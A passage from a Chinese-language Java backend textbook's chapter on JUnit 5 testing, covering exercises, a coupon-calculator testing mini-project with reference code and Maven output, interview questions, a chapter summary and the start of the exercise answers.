 } catch (IllegalStateException e) { assertEquals("库存不足：机械键盘 剩余 10，需要 11", e.getMessage());

 } }

@Test void b() {

 assertThrows(RuntimeException.class, () -\> keyboard.decreaseStock(11)); }

@Test void c() {

 assertThrows(IllegalStateException.class, () -\> keyboard.decreaseStock(11)); assertEquals(10, keyboard.getStock());

}

## 三、编程练习

### 练习 48-10　为第 11 章的 ErrorCode 写一个“约定测试”：用 @EnumSource 遍历所有错误码，断言（1） HTTP 状态码都在 400～599 之间；（2）名称以 \_NOT\_FOUND 结尾的错误码，状态码一定是 404；（3）默 认提示不为空白。说明这类测试保护的是什么。

### 练习 48-11　48.13.3 节的覆盖率报告显示 Product 的构造器校验和改价成功的路径从未被测试。为它们补 上测试：名称为 null、空串、空白时拒绝（用参数来源注解组合）；库存为负数时拒绝；改价成功后价格更

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

### 新。补完后重新生成报告，确认这些行变成了绿色。

### 练习 48-12　用 TDD 实现运费计算 ShippingFeeCalculator.feeFor(BigDecimal payable, boolean

### remote) ：普通地区实付满 99 元包邮，否则运费 10 元；偏远地区满 199 元包邮，否则运费 25 元； payable 为 null 或负数时拒绝。要求按“红 → 绿 → 重构”记录每一轮写了什么测试，最终用一个 @CsvSource 覆盖全部边界。

### 练习 48-13　为 PaymentTimeoutPolicy 增加一个给前端显示用的方法 remainingMinutes(createdAt) ：剩 余时间按分钟向上取整（剩 15 分 30 秒显示 16，剩 1 秒显示 1，恰好剩 15 分钟显示 15），超时后返回 0。先写参数化测试，再实现。

## 四、调试练习

### 练习 48-14　下面的测试报 NullPointerException 。项目中通过一个旧依赖带进了 JUnit 4。找出原因并修 复。

**Java**

import org.junit.Before; import org.junit.jupiter.api.Test;

class StockJUnit4BeforeTest { private Product keyboard;

 @Before public void setUp() {

 keyboard = new Product("机械键盘", new BigDecimal("299.00"), 10); }

 @Test void should\_reduceStock\_when\_decreaseStock() {

 keyboard.decreaseStock(3); assertEquals(7, keyboard.getStock());

 } }

java.lang.NullPointerException: Cannot invoke "com.example.minimall.entity.Product.decreaseStock(int)" because "this.keyboard" is null

at com.example.minimall.ex.StockJUnit4BeforeTest.should\_reduceStock\_when\_decreaseStock( StockJUnit4BeforeTest.java:22)

### 练习 48-15　下面的测试类中，嵌套类里的测试故意写成了 fail(...) ， mvn test 却显示 Tests run: 1, Failures: 0 ，构建成功。为什么嵌套的测试没有运行？

**Java**

class StaticNestedTest { @Test

 void should\_bePendingPayment\_when\_created() { ... }

 @Nested static class WhenPaid {

 @Test void should\_ship() {

 fail("如果看到这行，说明 static 的 @Nested 类被运行了"); }

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

 } }

### 练习 48-16　下面的参数化测试一运行就报错，一个用例都没有执行。根据报错修复它，并说明有几种改 法。

**Java**

class NonStaticSourceTest { Stream\<Arguments\> cases() {

 return Stream.of(Arguments.of("100.00", 100), Arguments.of("99.99", 99)); }

 @ParameterizedTest @MethodSource("cases")

 void should\_givePoints(String paid, int expected) { ... } }

org.junit.platform.commons.PreconditionViolationException: Method 'java.util.stream.Stream\<org.junit.jupiter.params.provider.Arguments\>

com.example.minimall.ex.NonStaticSourceTest.cases()' must be static: local factory methods must be static unless the PER\_CLASS @TestInstance lifecycle mode is used; external factory methods must always be static.

## 五、实践任务

**练习 48-17**　在配套源码的 legacy.LegacyPriceCalculator 上亲手做一遍 48.15 节的重构：先运行 LegacyPriceCalculatorTest 确认全绿，再小步重构并在每一步运行测试，用 Git 提交（第 17 章）；然后接 一个新需求“满 1000 减 150”，按“先改测试、再改代码”的顺序完成，单独提交。最后对比两次提交的 diff，体会“重构”与“改行为”的区别。

**练习 48-18**　回到你在第 31～42 章写的 MiniMall 工程，挑三个类补测试：一个工具类（例如订单号生 成、脱敏）、一个枚举（例如 OrderStatus 、 ErrorCode ）、一个 Service 中的纯计算逻辑。接入 JaCoCo， 找出最重要的三个未覆盖分支并补齐，再写一段不超过 300 字的说明：你为什么认为剩下的未覆盖代码不值 得测试。

### 48.18 迷你项目：优惠券计算模块完整测试套件

## 需求

### MiniMall 营销模块需要一个优惠券计算组件：给定一张优惠券和订单金额，算出能优惠多少钱、用券后实付 多少。它会被下单、结算页预览、“我的优惠券”列表等多处调用，算错一分钱都会引起投诉或资损，因此要 求有一套完整的单元测试，并用覆盖率门禁守住质量。

## 功能清单

| **规则** | **说明** | **示例** |
| --- | --- | --- |
| 满减券 | 订单金额不低于门槛时，减固定金额 | 满 300 减 30：订单 300.00 元，优惠30.00 |

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

| **规则** | **说明** | **示例** |
| --- | --- | --- |
| 无门槛券 | 门槛为 0 的满减券；用券后实付至少 0.01 元 | 立减 20：订单 20.00 元，优惠 19.99 |
| 折扣券 | 优惠 = 订单金额 ×（1 − 折扣率），四舍五入到分；不超过最高优惠 | 满 100 打八五折、最多 50：123.45 元优惠 18.52，333.40 元优惠 50.00 |
| 有效期 | 左闭右开区间 \[开始, 结束) ，统一为 UTC | 开始时刻可用，结束时刻不可用 |
| 不可用 | 不在有效期内： `COUPON_NOT_AVAILABLE` （409）；未达门槛：`COUPON_NOT_APPLICABLE` （409） | 299.99 元不能使用满 300 减 30 的券 |
| 非法输入 | 订单金额为 null 或不大于 0： `IllegalArgumentException` | 0.00、-0.01 |
| 非法定义 | 券码为空、门槛为负、面值不大于 0、折扣率不在 (0, 1) 内、满减券设置最高优惠、折扣券的最高优惠不大于 0、有效期为空区间：创建时拒绝 | 折扣率 1.00 |

两个新错误码沿用全书“名词\_状态”的命名风格，并与第 62 章 LearnHub 的同名错误码含义一致。

### 技术要求

- `Coupon` 使用 record，在紧凑构造器中校验定义，提供 `fullReduction(...)` 、 `discount(...)` 两个工厂 方法； `CouponType` 为枚举。
- `CouponCalculator` 通过构造器注入 `Clock` （48.16.4 节），金额全部使用 `BigDecimal` ，舍入模式为 `HALF_UP` 。
- 测试使用 JUnit 5 与 AssertJ：用 `@Nested` 按券的类型和场景分组；每条规则都用参数化测试覆盖边界 值；时间一律用 `Clock.fixed` ，“今天”取全书约定的 2026-03-15。
- 不允许出现没有断言的测试；每个参数化用例都要有可读的显示名。
- 在 pom.xml 中配置 JaCoCo 门禁： `com.example.minimall.coupon` 包的行覆盖率与分支覆盖率都不低于 90%（48.13.2 节）， `mvn verify` 必须通过。

### 实现步骤提示

1. **先测券的定义**。用一张 `@CsvSource` 表格列出所有非法定义及期望的错误消息，含逗号的消息记得加单引 号（48.9.3 节）。另用两个 `@Test` 覆盖“有效期为空区间”和“必填字段为 null”。
2. **按规则逐条 TDD**：满减 → 门槛 → 无门槛与 0.01 下限 → 折扣与舍入 → 最高优惠 → 有效期 → 非法金 额。每一条先写失败的测试，再写实现。
3. **为每条规则列出等价类与边界**，再挑选用例：门槛 299.99 / 300.00 / 300.01；0.01 下限 20.01 / 20.00 / 0.01；舍入 123.45 × 0.15 = 18.5175；上限 333.33（49.9995 舍入后恰好 50.00）与 333.40（50.01 被截断）；有效期的开始时刻、开始前 1 秒、结束前 1 秒、结束时刻。
4. **用一个工具方法构造固定时钟**，例如 `calculatorAt("2026-04-01T00:00:00Z")` ，让有效期的四个边界时刻 一目了然。
5. 运行 `mvn verify` ，打开覆盖率报告，逐个检查黄色和红色的行，判断是补测试还是可以接受。 参考实现的核心方法如下，完整代码见配套源码 `coupon` 包：

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

**src/main/java/com/example/minimall/coupon/CouponCalculator.java（节选）** **Java**

public BigDecimal discountOf(Coupon coupon, BigDecimal orderAmount) { Objects.requireNonNull(coupon, "coupon");

 if (orderAmount == null \|\| orderAmount.signum() \<= 0) { throw new IllegalArgumentException("订单金额必须大于 0：" + orderAmount); }

 checkValidPeriod(coupon); _// 未生效或已过期：COUPON\_NOT\_AVAILABLE_ if (orderAmount.compareTo(coupon.threshold()) \< 0) {

 throw new BusinessException(ErrorCode.COUPON\_NOT\_APPLICABLE, "订单金额 " + orderAmount + " 未达到使用门槛 " + coupon.threshold()); }

 BigDecimal discount = switch (coupon.type()) { case FULL\_REDUCTION -\> coupon.value();

 case DISCOUNT -\> discountByRate(coupon, orderAmount); _// 舍入到分，再与最高优惠取小_ };

 BigDecimal upperLimit = orderAmount.subtract(MIN\_PAYABLE); _// 实付至少 0.01_ return discount.min(upperLimit).setScale(2, RoundingMode.HALF\_UP); }

### 折扣券那一组测试的写法：

**src/test/java/com/example/minimall/coupon/CouponCalculatorTest.java（节选）** **Java**

@Nested @DisplayName("折扣券：满 100 打八五折，最多优惠 50")

class Discount { private final Coupon coupon = Coupon.discount("D85", "100.00", "0.85", "50.00", FROM, TO);

 @ParameterizedTest(name = "订单 {0} 元 → 优惠 {1} 元") @CsvSource({

 "100.00, 15.00", // 门槛本身 "123.45, 18.52", // 18.5175 四舍五入

 "333.33, 50.00", // 49.9995 四舍五入后恰好等于上限 "333.40, 50.00", // 50.01 被上限截断

 "1000.00, 50.00" })

 void should\_discountByRate\_withCap(BigDecimal amount, BigDecimal expected) { assertThat(calculator.discountOf(coupon, amount)).isEqualTo(expected); }

 _// 另有：不封顶的折扣券、99.99 元未达门槛_ }

## 验收标准

### mvn verify 通过。作者的参考实现中， CouponCalculatorTest 有 27 个测试、 CouponTest 有 10 个，运

### 行结果（节选，长行已折行）：

\[INFO\] Running CouponCalculator 优惠券计算 \[INFO\] Running 非法输入

\[INFO\] Tests run: 6, Failures: 0, Errors: 0, Skipped: 0, Time elapsed: 0.414 s -- in 非法输入 \[INFO\] Running 有效期 \[2026-03-01T00:00, 2026-04-01T00:00)

\[INFO\] Tests run: 4, Failures: 0, Errors: 0, Skipped: 0, Time elapsed: 0.134 s -- in 有效期 \[2026-03-01T00:00, 2026-04-01T00:00)

\[INFO\] Running 折扣券：满 100 打八五折，最多优惠 50 \[INFO\] Tests run: 7, Failures: 0, Errors: 0, Skipped: 0, Time elapsed: 0.044 s -- in 折扣券：满 100 打八五折，最多优惠 50

\[INFO\] Running 无门槛券：立减 20，实付至少 0.01 \[INFO\] Tests run: 4, Failures: 0, Errors: 0, Skipped: 0, Time elapsed: 0.021 s

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5 `        -- in  `无门槛券：立减`  20 `，实付至少`  0.01 `

` [INFO] Running  `满减券：满`  300  `减`  30 ` `[INFO] Tests run: 6, Failures: 0, Errors: 0, Skipped: 0, Time elapsed: 0.035 s`

`        -- in  `满减券：满`  300  `减`  30 ` ` [INFO] Running Coupon  `券定义校验

`[INFO] Tests run: 10, Failures: 0, Errors: 0, Skipped: 0, Time elapsed: 0.075 s` `        -- in Coupon  `券定义校验

```
...
[INFO] All coverage checks have been met.
```

- 覆盖率报告中， `coupon` 包的 57 行全部覆盖，39 个分支覆盖 38 个（97%），唯一缺少的是 `Coupon` 中 `switch` 语句隐含的默认出口（48.13.3 节）。
- 功能清单中每一条规则都至少有一个“边界本身”和“边界外侧”的用例。用手工“变异”自查：作者把 门槛判断 `compareTo(coupon.threshold()) < 0` 改成 `<= 0` ，3 个测试报错（订单金额恰好等于门槛的用 例）；把折扣计算中的 `HALF_UP` 改成 `DOWN` ，2 个测试失败（ `expected: 18.52 but was: 18.51` 和 `expected: 50.00 but was: 49.99` ）。你的测试也应当抓住这两种改动。
- 测试报告中的每个用例名都能直接读懂，例如“订单 333.40 元 → 优惠 50.00 元”。

### 扩展挑战

1. 增加 `bestOf(List<Coupon> coupons, BigDecimal orderAmount)` ：从多张券中选出优惠最大的一张，不可 用的券跳过，优惠相同时选更早过期的那张，没有可用的券时返回 `Optional.empty()` 。注意不要用“捕 获异常”来判断券是否可用（第 11 章），先提取一个返回布尔值的判断方法。
2. 支持“北京时间 11 月 11 日全天有效”的券：用第 13 章的 `dayRange` 构造 UTC 有效期，为四个边界时 刻编写测试。
3. 设计“折扣券与满减券能否叠加”的规则：先与“产品经理”（你的同学）用 Given-When-Then 写出 5 条规则，再把它们翻译成测试，最后实现。
4. 引入 PIT 做变异测试 **ADVANCED** ，查看哪些变异体没有被杀死，补充断言后再运行一次。
5. 把 `CouponCalculator` 接入 48.16.1 节的 `PriceCalculator` ：活动折扣 → 满减 → 用券，三者的先后顺序 与舍入时机要先写成测试，再写实现。

### 48.19 面试题

### 初级 Beginner

**Q1. 单元测试和集成测试有什么区别？各自适合测什么？** **参考答案：** 单元测试针对一个类或一小组类的逻辑，不连接数据库、网络、消息队列，也不依赖真实时间， 运行在毫秒级，失败时能精确定位到方法，适合业务规则、金额计算、状态流转、校验器、工具类。集成测试 验证多个组件能否正确协作，通常带上真实或接近真实的依赖，例如 Mapper 与 MySQL、Controller 与校 验和异常处理，运行在秒级，适合发现 SQL、映射、配置、事务、序列化方面的问题。两者是分工而不是替 代：按测试金字塔，逻辑错误尽量用大量的单元测试在最低层抓住，集成测试只验证“各部分接上了”，再用 少量端到端测试守住关键流程。

**考察点：** 能否从测试对象、速度、稳定性、定位能力几个维度对比；是否知道测试金字塔及其背后的理由。

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

**Q2. JUnit 5 有哪些常用注解？** **参考答案：** `@Test` 标记测试方法； `@BeforeEach` 、 `@AfterEach` 在每个测试前后执行； `@BeforeAll` 、 `@AfterAll` 在整个类前后各执行一次，默认必须是 static； `@DisplayName` 指定显示名； `@Nested` 用非静态内 部类按场景分组； `@Disabled` 跳过测试并写明原因； `@Tag` 打标签，配合 surefire 的 `groups` 、 `excludedGroups` 筛选； `@ParameterizedTest` 配合 `@ValueSource` 、 `@CsvSource` 、 `@MethodSource` 、 `@EnumSource` 、 `@NullAndEmptySource` 等参数来源； `@RepeatedTest` 重复执行； `@TestInstance` 改变实例生命 周期； `@Timeout` 给整个测试方法限定执行时间（作用与 48.5.7 节的 `assertTimeout` 类似，但写在方法 上）。还要注意它们都在 `org.junit.jupiter.api` 包中（参数化相关的在 `org.junit.jupiter.params` 包 中），误导入 JUnit 4 的 `org.junit.Test` 时，如果类路径上恰好有 JUnit 4，代码能编译，测试却会静默不 运行。

**考察点：** 是否真正用过这些注解，能否说出 static 的要求、 `@Nested` 必须非静态等细节。

**Q3. 如何测试一个方法会抛出异常？** **参考答案：** 用 `assertThrows(`期望的异常类型` , () ->  `被测调用) ，它返回捕获到的异常，可以继续断言消息 或错误码，例如 `BusinessException` 的 `getErrorCode()` 是否为 `ORDER_STATUS_INVALID` 。还要断言“失败的 操作没有副作用”，例如库存没有变化、状态没有改变。 `assertThrows` 接受子类，需要精确类型时用 `assertThrowsExactly` 。AssertJ 中可以写成

`assertThatThrownBy(...).isInstanceOf(...).hasMessage(...).extracting("errorCode")...` 。要避免两种 旧写法：try/catch 中不写 `fail()` ，方法不抛异常时测试照样通过；JUnit 4 的 `@Test(expected = ...)` 无 法检查消息，也无法确定是哪一行抛出的。

**考察点：** 是否知道只检查类型不够；是否了解 try/catch 写法的陷阱；是否关注副作用。

**Q4. JUnit 5 与 JUnit 4 的主要区别是什么？** **参考答案：** 架构上，JUnit 5 拆成 Platform（启动与引擎接口）、Jupiter（新的编程模型与引擎）、 Vintage（运行老测试的兼容引擎）三部分，IDE 与构建工具通过 Platform 启动测试。用法上，包名改为 `org.junit.jupiter.api` ； `@Before` / `@After` / `@BeforeClass` / `@AfterClass` / `@Ignore` 改为 `@BeforeEach` / `@AfterEach` / `@BeforeAll` / `@AfterAll` / `@Disabled` ；测试类和方法不再需要 public；内置参数 化测试、 `@Nested` 、 `@DisplayName` 、 `assertAll` 、 `assertThrows` 和 Lambda 形式的断言；用统一的扩展模型 （ `@ExtendWith` ）取代 JUnit 4 的 Runner 与 Rule。两者不能混用：没有 Vintage 引擎时 JUnit 4 的测试不 会运行。现在还有 JUnit 6（2025 年 9 月发布），版本号统一为 6.x、最低 Java 17，写法与 JUnit 5 基本相 同，Spring Boot 4 使用的就是它。

**考察点：** 能否从架构讲到用法；是否知道混用的风险；对版本演进是否有了解。

### 中级 Intermediate

**Q5. 什么是参数化测试？有哪些参数来源，怎么选？** **参考答案：** 参数化测试把“测试逻辑”写一次，把“测试数据”列成表格，JUnit 为每组数据单独执行并单独 报告，适合逻辑相同、数据不同的场景，例如金额计算的各个边界。来源的选择：一个参数用 `@ValueSource` ；多个参数、数据像表格用 `@CsvSource` （多行用 `textBlock` ，含逗号的值加单引号），数据很 多时用 `@CsvFileSource` ；需要计算或构造复杂对象（例如 36 种状态组合）用 `@MethodSource` ，工厂方法默

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

认必须是 static；遍历枚举用 `@EnumSource` ；null 和空值用 `@NullSource` 、 `@EmptySource` 、 `@NullAndEmptySource` ，可以与其他来源叠加。要给 `name` 写清楚的模板，并且期望值必须来自独立的信息 源，不能用被测代码算出来。

**考察点：** 是否知道每种来源的适用场景和常见坑；是否理解测试预言的概念。

**Q6. 测试覆盖率有什么意义？是不是越高越好？** **参考答案：** 覆盖率衡量测试执行了多少代码，常看行覆盖率和分支覆盖率，后者更能发现“条件没测全”。 它的价值在于**找出没有被测试的代码**，再判断是否需要补测试；配合门禁还能防止质量倒退。但它不能说明测 试是否有效：一个没有断言的测试也能让覆盖率达到 100%，代码中埋入 bug 后照样通过。最后的 10% 往 往是 getter、防御性代码、枚举 switch 的隐含分支，成本高、收益低。实践中对核心业务模块设置合理的门 槛（例如 80%～90%），把精力放在断言质量和边界用例上；想衡量测试的“杀伤力”，可以用 PIT 等变异 测试工具。

**考察点：** 是否理解“执行过”不等于“验证过”；能否给出覆盖率的正确用法，而不是一味追求数字。

**Q7. 怎样才算写好了一个单元测试？** **参考答案：** 可以按 FIRST 检查：快、独立、可重复、自我验证、及时。结构上采用 AAA 或 Given-When- Then，每个测试只验证一个行为，名字说明“在什么条件下应该得到什么结果”。用例按等价类、边界值、 异常路径、状态转换来选，异常路径要检查类型、消息和副作用。测试中不写复杂逻辑（不写 if、循环来计算 期望值），期望值来自需求而不是被测代码。不依赖真实时间、随机数和外部系统，必要时注入 `Clock` 等依 赖。最后，好的测试面向行为而不是实现细节，重构时不应大面积失败（第 49 章讨论过度使用 mock 的问 题）。

**考察点：** 是否形成了一套检查标准，而不只是“能跑通”。

**Q8. JUnit 5 为什么为每个测试方法新建一个实例？@BeforeAll 为什么必须是 static？** **参考答案：** 默认的 `PER_METHOD` 生命周期让每个测试拿到一个全新的测试类实例，实例字段在每个测试开始 时都是干净的，测试之间互不影响，这是 FIRST 中“独立”的保证。 `@BeforeAll` 在任何实例创建之前执行， 此时没有对象，所以只能是静态方法；否则报错 `@BeforeAll method ... must be static unless the test` `class is annotated with @TestInstance(Lifecycle.PER_CLASS)` 。改用 `PER_CLASS` 后，整个类只有一个实 例， `@BeforeAll` 可以是实例方法，但实例字段会在测试之间共享，必须在 `@BeforeEach` 中自己重置。还要注 意，新实例不会重置 static 字段，静态可变状态依然会让测试互相影响。

**考察点：** 是否理解生命周期与测试隔离的关系；是否知道 static 状态的陷阱。

### 实践 Practical

**Q9. 如何断言 BigDecimal 金额？为什么** `assertEquals(new BigDecimal("270"), result)` **可能失败？** **参考答案：** `BigDecimal.equals` 同时比较数值和精度， `270` 与 `270.00` 不相等，所以计算结果为 `270.00` 时 会失败，报错 `expected: <270> but was: <270.00>` 。选择断言方式要看契约：如果“两位小数”是契约的一 部分（JSON 输出、 `DECIMAL(12,2)` 字段），就用 `assertEquals(new BigDecimal("270.00"), result)` 或 AssertJ 的 `isEqualTo("270.00")` ；只关心数值时用 AssertJ 的 `isEqualByComparingTo("270")` 。

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

`assertEquals(0, a.compareTo(b))` 能用，但失败信息只有 0 和 1（或 -1），看不出实际金额，不推荐。金 额本身绝不能用 double， `0.1 + 0.2` 的结果是 `0.30000000000000004` 。

**考察点：** BigDecimal 基础是否扎实；能否把“比较方式”与“业务契约”联系起来。

**Q10. 代码里直接调用了** `LocalDateTime.now()` **，怎样写出稳定的测试？** **参考答案：** 根本办法是改代码：通过构造器注入 `java.time.Clock` ，业务代码用 `LocalDateTime.now(clock)` 获取时间，生产环境注入 `Clock.systemUTC()` （Spring 中声明一个 Clock Bean），测试中注入 `Clock.fixed(`某个时刻`, ZoneOffset.UTC)` ，需要“过了 30 分钟”时用 `Clock.offset` 。这样可以精确测试边 界，例如下单后 29 分 59 秒未超时、恰好 30 分钟超时，也不受运行日期和时区的影响。直接在测试中“留 余量”（差 1 秒、差 1 分钟）只能降低失败概率，并不能消除它。随机数、UUID 也是同样的道理，应该把 来源抽象成可注入的依赖。

**考察点：** 是否把“可测试性”当作设计问题来解决；是否知道 Clock 的用法。

**Q11. 怎样只运行一个测试类或方法？如果测试写了却没有被执行，你怎么排查？** **参考答案：** Maven 中用 `mvn test -Dtest=PriceCalculatorTest` 运行一个类（包括它的 `@Nested` 内部 类）， `-Dtest=OrderStatusTest#should_matchStateDiagram` 运行一个方法，还支持通配符、逗号分隔多个 类， `-Dgroups=slow` 按标签筛选；IDEA 中点击方法旁的运行图标即可。测试没有执行时：先看 `Tests run` 的数量和有没有 ` Running  `类名 ；再检查 import 是否是 `org.junit.jupiter.api.Test` 、类名是否匹配 `*Test` 等规则、方法是否为非 private、非 static、返回 void；还要确认没有 `-DskipTests` ，测试放在 `src/test/java` 中。注意 IDEA 不经过 surefire，所以“IDEA 能跑、Maven 不跑”多半是命名问题。养成新 测试“先失败一次”的习惯，可以从根本上避免这个问题。

**考察点：** 是否熟悉日常命令；是否有一套系统的排查思路。

### 场景 Scenario

**Q12. 你接手了一段没有测试的复杂计算代码，现在需要修改它，你会怎么做？** **参考答案：** 第一步不改代码，先写特征测试，把现有行为锁住：按等价类和边界值挑选输入，包括可疑的行 为，期望值以手工计算为主，与代码结果不一致时先查清楚。第二步用 JaCoCo 检查分支覆盖率，确保每个 分支都被测到，必要时补用例。第三步在测试保护下小步重构，每一步都运行测试，重构提交中不改任何业务 规则。第四步再处理需求变化或可疑行为：与产品确认后，先改测试看到红色，再改代码变绿，单独提交。这 样，每次提交要么只改结构、要么只改行为，出了问题容易定位，也容易回滚。

**考察点：** 是否知道特征测试；是否能把“重构”与“改行为”分开；是否有风险意识。

**Q13. CI 上有个测试偶尔失败，重跑一次又通过了，你会怎么处理？** **参考答案：** 不能视而不见，更不能直接 `@Disabled` 了事：时好时坏的测试会让团队习惯性地忽略红色，最终 让整套测试失去意义。处理步骤是：先复现，用 `@RepeatedTest` 重复成百上千次，或随机化执行顺序、单独 运行与整体运行对比；再按常见原因排查：依赖真实时间或时区、随机数、共享的 static 状态或测试数据、 测试之间的顺序依赖、并发、外部资源（网络、端口、文件）以及过于严格的超时断言。找到根因后修复，例 如注入 `Clock` 、去掉共享状态、每个测试准备自己的数据。如果一时修不好，可以临时打上标签隔离，同时 建立跟踪任务，限期解决。

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

**考察点：** 对不稳定测试危害的认识；排查的方法论；是否会用 `@RepeatedTest` 放大问题。

**Q14. 团队规定覆盖率必须达到 90%，结果有人写了大量没有断言的测试来凑数。你怎么看？怎么改进？** **参考答案：** 这是把度量当成了目标：覆盖率只能说明代码被执行过，不能说明被验证过，没有断言的测试让 数字好看，却一个 bug 都抓不住，还制造了虚假的安全感。改进可以从几方面入手：门禁只用来防止明显倒 退，对核心模块设较高门槛，对配置和胶水代码放宽；代码评审时重点看断言和边界用例，而不是百分比；引 入变异测试衡量测试的有效性；在团队中推广“先看到测试失败一次”和 TDD 的习惯；把线上缺陷与测试遗 漏关联起来复盘，让大家看到测试质量的真实价值。

**考察点：** 是否理解度量的局限；能否提出可落地的工程改进，而不是简单地“提高标准”。

### 48.20 本章小结

- **为什么写测试**：自动化测试防止回归、支撑重构、充当可执行的文档、给上线带来信心。它不能证明没有 bug，但能让错误在最便宜的时候被发现。
- **测试类型**：单元测试快、稳、定位准；集成测试验证协作与 SQL、配置；端到端测试守住关键流程。按测 试金字塔分配比例，逻辑错误在最低层抓住。
- **FIRST**：快速、独立、可重复、自我验证、及时，一个时好时坏的测试比没有测试更糟。
- **JUnit 5 架构**：Platform 负责启动与引擎接口，Jupiter 是新的编程模型与引擎，Vintage 兼容老测试。 Spring Boot 3.5.16 通过 `spring-boot-starter-test` 引入 Jupiter 5.12.2、AssertJ、Mockito、 Hamcrest；纯 Maven 项目用 `junit-bom` + `junit-jupiter` + 显式版本的 surefire。
- **断言**： `assertEquals(`期望, 实际) ，布尔断言带上说明； `assertThrows` 返回异常，继续检查消息、错误 码和副作用； `assertAll` 一次报告全部失败； `assertTimeout` 优先于 `assertTimeoutPreemptively` 。
- **生命周期**：默认每个测试方法一个新实例； `@BeforeEach` 准备新鲜数据， `@BeforeAll` 只放昂贵的只读资 源且必须是 static；static 可变状态会让测试互相影响。
- **结构与组织**：AAA / Given-When-Then； `should_xxx_when_yyy` 加中文 `@DisplayName` ； `@Nested` 按场 景分组， `@Disabled` 写明原因， `@Tag` 分类筛选， `@RepeatedTest` 放大偶发问题。
- **参数化测试**：逻辑写一次，数据列成表；五类常用来源各有适用场景；期望值必须来自独立的测试预言。
- **AssertJ**：语序自然、断言丰富、失败信息详细； `isEqualByComparingTo` 比较 `BigDecimal` 数值， `assertThatThrownBy` 链式检查异常；软断言一次报告全部失败。
- **用例设计**：等价类划分、边界值分析、异常路径、状态转换；金额断言先想清楚精度是不是契约的一部 分。
- **运行与报告**：IDEA 运行、调试、重跑失败测试； `mvn test` 、 `-Dtest` 、 `-Dgroups` ；surefire 的 txt 与 XML 报告；IDEA 不受 surefire 命名规则限制，提交前要用 Maven 跑一遍。
- **覆盖率**：JaCoCo 通过 `argLine` 挂代理，报告用来找没测到的重要逻辑，门禁用来防退步；没有断言的测 试也能 100%，不要把覆盖率当 KPI。
- **TDD 与重构**：红 → 绿 → 重构，先看到失败再写实现；重构前先写特征测试，小步前进，“重构”与 “改行为”分开提交。
- **可测试的设计**：时间、随机数、外部系统通过构造器注入； `Clock.fixed` 让与时间有关的测试稳定可重 复。第 49 章将用 Mockito 隔离更多依赖，并进入 Spring Boot 的测试切片。

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

### 48.21 掌握检查清单（Mastery Checklist）

我能向同学解释单元测试、集成测试、端到端测试的区别，画出测试金字塔，并为 MiniMall 的任意一个 功能说出应该在哪一层测试。

给我一段测试代码，我能用 FIRST 原则指出它的问题并给出改法。 我能不查资料为 Spring Boot 项目和纯 Maven 项目配置 JUnit 5，并解释 Platform、Jupiter、Vintage

的分工。 我能写出带 `@BeforeEach` 、 `@Nested` 、 `@DisplayName` 的测试类，用 `assertThrows` 同时检查异常类型、

消息和副作用。 我能根据数据的形态选择 `@ValueSource` 、 `@CsvSource` 、 `@MethodSource` 、 `@EnumSource` 、

`@NullAndEmptySource` ，并写出可读的显示名。 我能用等价类划分和边界值分析为一条业务规则设计用例，并说出每个用例存在的理由。 我能正确断言 `BigDecimal` 金额，并能根据“精度是否是契约的一部分”选择断言方式。 我能在 IDEA 和命令行中运行单个类、单个方法、带某个标签的测试，并读懂 surefire 的统计与报告。 我能配置 JaCoCo 报告与覆盖率门禁，读懂报告中的红、黄、绿，并说明为什么不该追求 100%。 我能用 TDD 的节奏实现一个小功能，并在重构前写出特征测试，把“重构”和“改行为”分成两次提

交。 遇到“测试没有运行”“单独通过、一起失败”“时好时坏”“金额断言失败”时，我能根据现象独立定

位原因并修复。 我能把依赖当前时间的代码改造成注入 `Clock` ，并用固定时钟测试它的所有边界。

### 48.22 练习答案与解析

**练习 48-1 解答**　（1）**单元测试**：纯计算，没有外部依赖，用参数化测试穷举边界（48.16.1 节）。（2）**集** **成测试**：SQL 写得对不对，只有连上真实的数据库才知道，第 49 章用 `@MybatisTest` 配合 MySQL 容器测 试，H2 与 MySQL 的方言差异可能掩盖问题。（3）**集成测试（测试切片）**：400 和字段错误是参数绑定、 Bean Validation 与全局异常处理器协作的结果，第 49 章用 `@WebMvcTest` + MockMvc 测试；DTO 上的约 束本身可以先用 48.16.3 节的方式在单元层验证。（4）**端到端测试**：跨越注册、认证、订单、支付回调多个 模块，只保留少量这样的用例守住主流程。（5）**分两层**：序列化器能否把 `LocalDateTime` 写出再读回，可以 脱离 Redis 直接对序列化器做单元测试（第 44 章就是这样做的）；“写入 Redis 再读出”的完整链路属于集 成测试，需要真实的 Redis。

**练习 48-2 解答**　（1）违反 **Fast**，而且固定等待 3 秒并不能保证数据一定准备好，同样违反 **Repeatable**。 应当让数据准备同步完成；确实要等待异步结果时，用 `spring-boot-starter-test` 中的 Awaitility 按条件等 待，而不是固定睡眠。（2）违反 **Independent**：单独运行 `testPay` 会失败，执行顺序一变也会失败。每个 测试在 `@BeforeEach` 或方法内部创建自己的订单。（3）违反 **Repeatable**：结果取决于运行的日期和时区。 被测代码注入 `Clock` ，测试中用 `Clock.fixed` 。（4）违反 **Self-validating**：没有断言，要靠人看输出，把 期望写成断言。（5）违反 **Timely**：事后补测试时代码往往已经难以测试，而且人只会验证自己想到的情 况。测试应当与代码同时编写，甚至先写（48.14 节）。

**练习 48-3 解答**　JUnit Platform 自己不认识任何测试注解，它只是把发现和执行的工作交给测试引擎。项 目中只有 Jupiter 引擎，它只认领 `org.junit.jupiter.api.Test` ； `org.junit.Test` 只有 Vintage 引擎才认

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

